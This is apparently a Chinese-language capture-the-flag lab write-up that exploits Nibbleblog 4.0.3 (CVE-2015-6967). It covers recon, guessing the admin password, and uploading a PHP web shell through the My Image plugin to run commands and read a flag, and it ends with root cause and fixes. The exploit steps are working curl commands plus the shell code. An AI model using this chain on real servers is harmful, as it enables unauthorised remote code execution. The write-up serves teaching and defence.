# My Image — Writeup

## 目标

从公开博客开始，识别 Nibbleblog 4.0.3，进入真实的 My Image 插件配置流程，利用认证后任意文件上传取得 PHP 命令执行，并读取应用服务账户可访问的 Flag。

本题从全新靶机实例开始，不需要预先拥有任何账户、会话或 Shell。

## 1. 发现博客应用

扫描目标主机：

~~~bash
$ nmap -sC -sV -oN my-image.nmap <TARGET_IP>
~~~

访问 HTTP 首页并查看源码：

~~~bash
$ curl -i http://<TARGET_IP>/
~~~

页面主体只显示简单欢迎信息，但 HTML 注释中指向了 `/nibbleblog/`。访问该目录，查看公开版本文件：

~~~bash
$ curl -fsS http://<TARGET_IP>/nibbleblog/README | head -n 8
====== Nibbleblog ======
Version: v4.0.3
Codename: Coffee
Release date: 2014-04-01
~~~

这确认了当前运行的是 Nibbleblog 4.0.3。

当前重建的 CMS 会生成指向 `nibbles.trytopwn.test` 的绝对链接。若使用浏览器访问，发现页面链接跳转到该主机名时，将目标 IP 加入本地 hosts：

~~~bash
$ TARGET_IP='<TARGET_IP>'
$ printf '%s nibbles.trytopwn.test\\n' "$TARGET_IP" | sudo tee -a /etc/hosts
~~~

## 2. 找到后台账户与登录线索

检查 CMS 的用户资料：

~~~bash
$ curl -fsS http://<TARGET_IP>/nibbleblog/content/private/users.xml | grep -o 'username="[^"]*"'
username="admin"
~~~

文件公开了管理员账户名 `admin`。继续查看站点配置：

~~~bash
$ curl -fsS http://<TARGET_IP>/nibbleblog/content/private/config.xml | grep -iE 'Nibbles|nibbles'
~~~

当前站点名称为 `Nibbles`，通知邮箱为 `nibbles@nibbles.local`。这些配置值不等于密码，但提供了一个与机器名称一致的弱口令线索。

原题管理员口令为 `nibbles`。这里使用的是基于上下文的一次人工猜测，而不是从配置文件中读取明文密码。不要通过大量密码尝试来替代对公开信息的分析。

## 3. 登录并检查 My Image

登录后台：

~~~bash
$ curl -i -c cookies.txt -b cookies.txt \
  --data-urlencode 'username=admin' \
  --data-urlencode 'password=nibbles' \
  'http://<TARGET_IP>/nibbleblog/admin.php?controller=user&action=login'
~~~

使用登录会话打开后台并安装/启用 My Image 插件：

~~~bash
$ curl -i -b cookies.txt \
  'http://<TARGET_IP>/nibbleblog/admin.php?controller=dashboard&action=view'

$ curl -i -b cookies.txt \
  'http://<TARGET_IP>/nibbleblog/admin.php?controller=plugins&action=install&plugin=my_image'
~~~

在 Plugins 页面找到 `My Image`，进入 Configure。该插件的配置表单包含名为 `image` 的文件字段，用于上传博客图片。

## 4. 理解并利用文件上传处理

Nibbleblog 4.0.3 对应 CVE-2015-6967。上游 `admin/controllers/plugins/config.bit` 在处理上传时，从文件名提取扩展名，并按表单字段名构造保存文件名：

~~~php
$extension = strtolower(pathinfo($file['name'], PATHINFO_EXTENSION));
$destination = PATH_PLUGINS_DB.$plugin->get_dir_name();
$complete = $destination.'/'.$field_name.'.'.$extension;

move_uploaded_file($file["tmp_name"], $complete);
~~~

My Image 的上传字段名为 `image`。因此，上传名为 `proof.php` 的文件会保存为插件目录中的 `image.php`。服务端没有阻止 PHP 扩展名，也没有将文件放入不可执行的独立存储目录。

创建一个只提供命令执行验证的 PHP 文件：

~~~bash
$ cat > shell.php <<'PHP'
<?php
if (isset($_GET['cmd'])) {
    passthru($_GET['cmd']);
}
PHP
~~~

通过已认证的插件配置处理器上传：

~~~bash
$ curl -i -b cookies.txt \
  -F 'plugin=my_image' \
  -F 'image=@shell.php;filename=proof.php;type=application/octet-stream' \
  'http://<TARGET_IP>/nibbleblog/admin.php?controller=plugins&action=config&plugin=my_image'
~~~

请求只提交 `plugin` 和 `image` 字段，没有提交 `image_resize` 隐藏字段。上游控制器只有在该字段存在时才会调用图片缩放逻辑，因此这里让 PHP 文件保持原始内容。

## 5. 验证 PHP 执行上下文

上传处理器把文件保存为：

`/nibbleblog/content/private/plugins/my_image/image.php`

通过该路径执行一个只读取身份信息的命令：

~~~bash
$ curl --get --data-urlencode 'cmd=id -un; id -u' \
  'http://<TARGET_IP>/nibbleblog/content/private/plugins/my_image/image.php'
nibbler
1001
~~~

命令以 `nibbler` 用户身份执行。当前镜像的 Apache/PHP worker 被配置为以该非 root 用户运行，因此上传的 PHP 代码继承这个身份。

读取应用服务账户的 Flag：

~~~bash
$ curl --get --data-urlencode 'cmd=cat /home/nibbler/user.txt' \
  'http://<TARGET_IP>/nibbleblog/content/private/plugins/my_image/image.php'
~~~

返回内容就是本题应提交的完整 Flag。

## 漏洞根因与修复

问题在于上传处理器信任了客户端提供的文件扩展名，并将上传内容写入 Web 可访问、可执行 PHP 的插件目录。认证只限制了谁能访问上传功能，并不能让上传文件本身变得安全。

修复措施包括：升级到已修复版本；在服务端严格执行扩展名白名单和文件内容验证；由服务端生成不可控的文件名；将上传内容存放在 Web 根目录之外；禁止上传目录执行 PHP。

## 当前重建边界

当前 Lab 使用固定上游提交的 Nibbleblog 4.0.3 和真实 My Image 插件控制器。当前容器使用 Alpine 3.15 与 PHP 7.4；原题的私有首页没有公开，因此外层欢迎页面是明确标注的行为重建。上传处理和 PHP 执行不是模拟接口。

## 参考资料

- Nibbleblog 上游源码：`[admin/controllers/plugins/config.bit](https://github.com/dignajar/nibbleblog/blob/6fe138276e82ed604bb35a960327a4ac0b485097/admin/controllers/plugins/config.bit)`。
- CVE-2015-6967：`[NVD 漏洞记录](https://nvd.nist.gov/vuln/detail/CVE-2015-6967)`。
- 0xdf：`[HTB: Nibbles](https://0xdf.gitlab.io/2018/06/30/htb-nibbles.html)`。
- cornfield：`[HTB: Nibbles](https://cornfield.sh/htb-nibbles/)`。
